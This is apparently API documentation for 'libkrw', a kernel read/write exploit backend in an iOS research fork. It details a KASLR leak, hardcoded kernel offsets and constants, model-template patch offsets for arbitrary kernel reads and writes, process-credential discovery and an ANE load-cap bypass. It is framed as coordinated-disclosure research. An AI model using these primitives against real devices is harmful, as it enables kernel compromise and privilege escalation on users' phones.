# libkrw backend API

> **AI-generated security research.** Owner device + Apple's shipped firmware; coordinated
> disclosure. Target: `iPhone17,5` / iOS 27.0 RC `24A435` only.

`lara/kexploit/libkrw.m` is the self-contained F2 kernel R/W backend that this fork uses in
place of lara's original upstream exploit. It is declared in
`lara/kexploit/libkrw.h` and called by `krw_bridge.m`'s `ds_*` wrappers and by every
post-exploit feature (`pe/vfs.m`, `pe/sbx.m`, `pe/apfs.m`, `decrypt.m`, `TaskRop/vm.m`,
`ota.m`, `screentime.m`).

---

## 1. Lifecycle

### `int krw_init(void)`

1. Prepare `Documents/krw_tmp` (emitted models) and `Documents/krw_leak` (decmpfs leak
   files); remove stale `krw_*` / `leak_*` files.
2. `krw_init_open()`: `dlopen` `AppleNeuralEngine`, resolve `_ANEModel`,
   `_ANESandboxingHelper`, `_ANEDaemonConnection`, retain `daemonConnection` (fallback
   `userDaemonConnection`), open one persistent type-1 `ANEDriver` connection.
3. Load `f2leak_tpl.hwx` (21-op) and `leak23.hwx` (23-op) from the app bundle into
   `NSMutableData`.
4. `krw_pin_slide()`: CVE-2026-132412 decmpfs leak + 512 sel0 threads per loop; scan for the
   four known sel0 return sites; require ≥12 hits, all 4 LRs, ≥2× second-best; then release
   the benign model.
5. Calibrate `C` with Target B (`0xfffffff0074475b8 + slide`, expected
   `0x2e6d6f63006d6172`); verify Target A (`0xfffffff008c1ba80 + slide`, expected
   `0xa9ba6ffcd503237f`).
6. `krw_find_task()`: `P = kread64(g_ANEDriver)` (`0xfffffff00b8b4380 + slide`); walk
   `P+0x798` buckets (`P+0x7a0` count, `P+0x7c8` lock); bucket node → `cc = kread64(node+0x18)`;
   match `cc+0xe8` low32 == `getpid()`; `task = kread64(cc+0xe0)`; `proc = task − 0x768`.
7. Verify `proc+0x60` pid and `task+0x6c8 & 1`; `proc+0x18 → proc_ro`; `proc_ro+0x00 ==
   proc`; `proc_ro+0x08 == task`; `proc_ro+0x30 → ucred`; `ucred+0x18 == geteuid()`;
   `ucred+0x1c == getuid()`; `task+0x28 → vm_map`; `vm_map+0x58 → pmap`;
   `kernel_pmap` at `0xfffffff00b774990 + slide` with `tte`/`ttep` at `+0`/`+8`.
8. `krw_fix_ane_cap()`: `D = kread64(P+0x90)`; if `*(u32*)(D+0x7c) == 0x80`, write
   `0x7fffffff` and read back (fallback: reset `P+0x780 = 0`, disable auto-unload).
9. Mark ready, log `init ok slide=… C=… proc=… task=… proc_ro=… ucred=… pmap=…`.

Returns `0` on success, or a negative stage code:

| Code | Stage |
|---:|---|
| `-6` | templates failed to load |
| `-7` | slide pin failed (probabilistic; retry) |
| `-8` / `-9` / `-10` | calB load failed / Target A load failed / Target A mismatch |
| `-11` | ANE hash walk failed |
| `-12` / `-13` | proc pid/flag read failed / pid or flag mismatch |
| `-14` / `-15` | proc_ro/vm_map read failed / not canonical |
| `-16` / `-17` | proc_ro back/owner/ucred read failed / verification failed |
| `-18` / `-19` | ucred uid reads failed / uid/euid mismatch |
| `-20` / `-21` | pmap read failed / not canonical |
| `-22` / `-23` | kernel_pmap tte/ttep read failed / invalid |
| `-24` | ANE cap fix failed |

`ds_run()` retries `krw_init()` up to **10 times** with `krw_fini()` + 1.5 s sleep between
attempts; the UI exposes the log and the exploit progress.

### `void krw_fini(void)`

Unloads the op and benign models, closes the type-1 connection, releases templates/daemon
connection, frees leak buffers/counters, removes stale `krw_*`/`leak_*` files, clears
`gInited` and `gCtx.ready`.

### `const krw_ctx_t *krw_ctx(void)`

Returns the read-only context (`krw_ctx_t` in `libkrw.h`):

| Field | Meaning |
|---|---|
| `ready` | 1 after successful init |
| `slide` / `kernel_base` | pinned KernelCache slide / `0xfffffff007004000 + slide` |
| `C` | sel0 calibration constant (`out+0x80 − *(u64*)T`) |
| `P`, `buckets`, `lock`, `cc` | `g_ANEDriver` object, `P+0x798`, `P+0x7c8`, our ANE client context |
| `task`, `proc`, `proc_ro`, `ucred` | our task/proc and their read-only structures |
| `vm_map`, `pmap` | our `vm_map` and pmap |
| `kernel_pmap`, `kp_tte`, `kp_ttep`, `kp_delta` | kernel pmap and page-table pointers |
| `ane_D`, `ane_max`, `cap_mode` | ANE cap object `D`, original max, mode 1 (raised) or 2 (count reset) |
| `pa_ucred`, `pa_proc_ro` | always 0 (`krw_va_to_pa` disabled) |

---

## 2. Read/write API

| Function | Behaviour |
|---|---|
| `int kread64(uint64_t T, uint64_t *out)` | validates canonical kernel pointer (`T >= 0xffffff8000000000`); patches 21-op template with `V64 = T − 0x70`, `delta20=0x08`, `delta28=0xffffe180`; loads model via `aned`; `sel0(programHandle)`; `*out = out80 − C`; unloads model. **`T` must be mapped** — the load path dereferences `T` before returning. |
| `int kread32/16/8(uint64_t a, ...)` | reads aligned 8-byte word at `a & ~7`, shifts by `(a & 7) * 8` |
| `int kread_buf(uint64_t addr, void *buf, size_t len)` | loops over aligned 8-byte words, copies requested bytes |
| `int kwrite64(uint64_t T, uint64_t V)` | patches 23-op template: saved `x20 = T` (`P=0x16d/0x16e`, `0x524` low/high), saved `x21 = V` (`P=0x16b/0x16c`), `P=0x129` `0x656=0x18` (move `x28` store to `resource+0x1f38`), `P=0x171` `0x656=0`; loads model (no `sel0` needed); unloads model |
| `int kwrite32/16/8(uint64_t a, ...)` | RMW: `kread64` aligned word, splice bytes, `kwrite64` |
| `int kwrite_buf(uint64_t addr, const void *buf, size_t len)` | loops over aligned 8-byte words; full aligned qwords are written directly, partial words use RMW |
| `int krw_selftest(void)` | prints context, kreads Target B/Target A, checks kread32/16/8, writes/restores `proc+0x28` with 64/32/16/8-bit patterns, prints latency averages; returns 0 on success |

Every `kread64`/`kwrite64` is a fresh model load (plus one `sel0` for reads); latency is
~2–5 ms on device. `kread_buf`/`kwrite_buf` compose multiple model loads, so keep buffers
small and loops bounded.

---

## 3. Address helpers

* `uint64_t kslide(void)` — pinned slide.
* `uint64_t kbase(void)` — `0xfffffff007004000 + slide`.
* `uint64_t ksym(const char *name)` — small 24A435 symbol table (`kernel_base`,
  `g_ANEDriver`, `gRegistryRoot`, `kernel_pmap`, `kernproc`, `allproc`, `targetB`,
  `targetA`, `AppleSmartIO_vtable`, `AppleSmartIOControl_vtable`, `IODARTMapper_vtable`,
  `AppleT8110DART_vtable`, `sel0_lr_0..3`), returned with the slide added.
* `int krw_is_kptr(uint64_t v)` — canonical kernel pointer check.
* `int krw_is_mapped(uint64_t va)` — conservative non-dereferencing validity check.
* `int krw_va_to_pa(uint64_t va, uint64_t *pa)` — **disabled** (returns `-1`); the kernel
  page-table VA aperture was not proven kread-safe on this build (run10 panic 21).
* `void krw_set_verbose(int v)` / `void krw_set_auto_unload(int v)` /
  `int krw_load_count(void)` — diagnostics/model-lifecycle controls.

---

## 4. lara's `ds_*` wrappers

`lara/kexploit/krw_bridge.m` maps lara's feature API onto libkrw:

| lara API | libkrw implementation |
|---|---|
| `ds_run()` | `krw_set_verbose(1)`; up to 10× `krw_init()` with `krw_fini()` + 1.5 s between attempts; `krw_selftest()`; sets `kernel_base`/`kernel_slide`/`our_proc`/`our_task`; marks `g_ds_ready` |
| `ds_is_ready()` | `g_ds_ready` |
| `ds_get_kernel_base/slide` | `krw_ctx()->kernel_base` / `->slide` |
| `ds_get_our_proc/task` | `krw_ctx()->proc` / `->task` |
| `ds_kread64/32/16/8` | `kread64/32/16/8`; `ds_kread64_checked` retries up to 8× and requires two identical reads |
| `ds_kwrite64/32/16/8` | `kwrite64/32/16/8`; `ds_kwrite64_checked` retries up to 6× with readback verification |
| `ds_kread/kreadbuf/kwrite/kwritebuf` | `kread_buf` / `kwrite_buf` |
| `ds_kwritezoneelement` | `kwrite_buf` |
| `ds_kreadptr/smrptr/kallocarrdec/isvalid` | lara semantics over libkrw reads; `t1sz_boot` from offsets (`0x19` on A15+) |
| `ds_get_pcbinfo/rw_socket_pcb` | 0 (socket primitive not used) |
| `ds_supports_kcall()` | false |

---

## 5. Related Terminus port

A separate experimental port (`laraTERMINUS`, kept outside this repository) preserves the
Terminus public header `krw.h` verbatim and implements its API
(`krw_init(logger)`, `krw_deinit`, `krw_kreadbuf`, `krw_kwritebuf`, `krw_kwrite64_exact`,
`krw_kzero64`, `krw_kmax64`, `krw_kread_bulk_session_begin/end`, `krw_kwrite64_observed`,
`krw_transport_quiesce`, `krw_is_ready`, `krw_info`, `krw_last_error`, `krw_run_probe`,
`krw_run_bulk_probe`) over this same F2 backend. It also adds an exact
`iphone17,5-24a435` Terminus profile and a profile derivation tool. In that port:

* the backend entry points are renamed `lara_krw_init`/`lara_krw_fini` to free the Terminus
  `krw_init` symbol;
* the Terminus HWX carrier templates are recorded in the profile but not executed
  (`templates_validated=false`, `runtime_validated=true`);
* the bulk `host_statistics64` session, observed write, and bulk probe fail closed
  (`-4`/`NotReady`), and `kmax64` is a compare-then-write rather than a single hardware
  transaction;
* writes snapshot, read back, and roll back on mismatch.

This repository does not include `lara/kexploit/terminus/`, `device_profiles/`, or `tools/`;
it calls the `libkrw` API directly.

---

## 6. Known limits

* **Leak-pin variance**: per-attempt success is probabilistic; retry logic + reboot is the
  documented recovery.
* **Read target must be mapped**: never read an unvalidated candidate address.
* **Fresh model per operation**: each kread/kwrite is a 294,912-byte model load; large
  buffer I/O is many loads.
* **No RO/SPTM writes**: writes to read-only zones fault and panic.
* **`krw_va_to_pa` disabled**.
* **`proc+0x08` is not ucred**: on 27.0 `proc+0x18 → proc_ro → +0x30 → ucred`; the device
  shows `proc+0x08` is `p_list.le_prev` (the `allproc` list head pointer).
* **ANE cap**: raising `D+0x7c` to `0x7fffffff` is required for >128 model loads per boot;
  the fork does this once per init and verifies the readback.
